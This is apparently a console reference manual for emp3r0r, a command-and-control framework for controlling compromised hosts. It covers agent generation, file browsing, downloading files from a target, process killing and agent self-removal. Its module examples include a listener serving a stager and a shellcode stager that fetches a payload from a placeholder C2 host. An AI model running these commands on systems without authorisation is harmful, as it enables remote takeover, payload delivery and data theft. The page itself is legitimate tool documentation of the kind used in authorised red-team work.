# Console Interface

The emp3r0r console is a powerful command-line interface based on [Cobra](https://github.com/spf13/cobra) and [Reeflective Console](https://github.com/reeflective/console). It provides tab completion, history, and a structured command hierarchy.

## Navigation and Help

- **Tab Completion**: Press `TAB` to auto-complete commands, file paths, and options.
- **Help**: Type `help` or `?` to see available commands. Type `help <command>` for specific command usage.
- **Exit**: Type `exit`, `quit`, or `q` to leave the console.

## Core Commands

| Command               | Description                                                             |
| :-------------------- | :---------------------------------------------------------------------- |
| `ls_targets`          | List all connected agents.                                              |
| `target <id/tag>`     | Select an active agent to interact with.                                |
| `ls_modules`          | List all available modules.                                             |
| `<module_name>`       | Run a module directly as a root command with flags.                     |
| `search <keyword>`    | Search for a module by keyword.                                         |
| `generate`            | Generate a new agent binary. Use flags like `--type`, `--arch`, `--cc`. |
| `debug --level <0-3>` | Set the debug logging level.                                            |

## Module Commands

Module commands are literal root commands. Use `TAB` to complete module names and flags.

Examples:

```bash
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

Use `--help` on any module command to view its flags and descriptions.

## File System Commands

These commands operate on the **selected agent's** file system.

| Command                            | Description                                      |
| :--------------------------------- | :----------------------------------------------- |
| `ls [dir]`                         | List directory contents.                         |
| `cd <dir>`                         | Change working directory.                        |
| `pwd`                              | Print working directory.                         |
| `cat <file>`                       | Display file contents.                           |
| `rm <file>`                        | Remove a file or directory.                      |
| `mkdir <dir>`                      | Create a directory.                              |
| `cp <src> <dst>`                   | Copy a file on the remote system.                |
| `mv <src> <dst>`                   | Move/rename a file on the remote system.         |
| `get --path <remote_path>`         | Download a file from the agent to the C2 server. |
| `put --src <local_file> --dst mem:///<remote_name>` | Upload a file from the C2 server to the agent.   |

## Network Commands

| Command      | Description                                      |
| :----------- | :----------------------------------------------- |
| `net_helper` | Show network interfaces and routes on the agent. |

## System Commands

| Command      | Description                              |
| :----------- | :--------------------------------------- |
| `ps`         | List running processes.                  |
| `kill <pid>` | Terminate a process.                     |
| `suicide`    | Remove the agent from the target system. |

## Tips

- **Context Awareness**: The prompt changes to reflect the selected agent and current working directory.
- **History**: Use Up/Down arrows to navigate command history.
- **Shortcuts**: Many commands have aliases (e.g., `ls_targets` might have a shorter alias, check `help`).
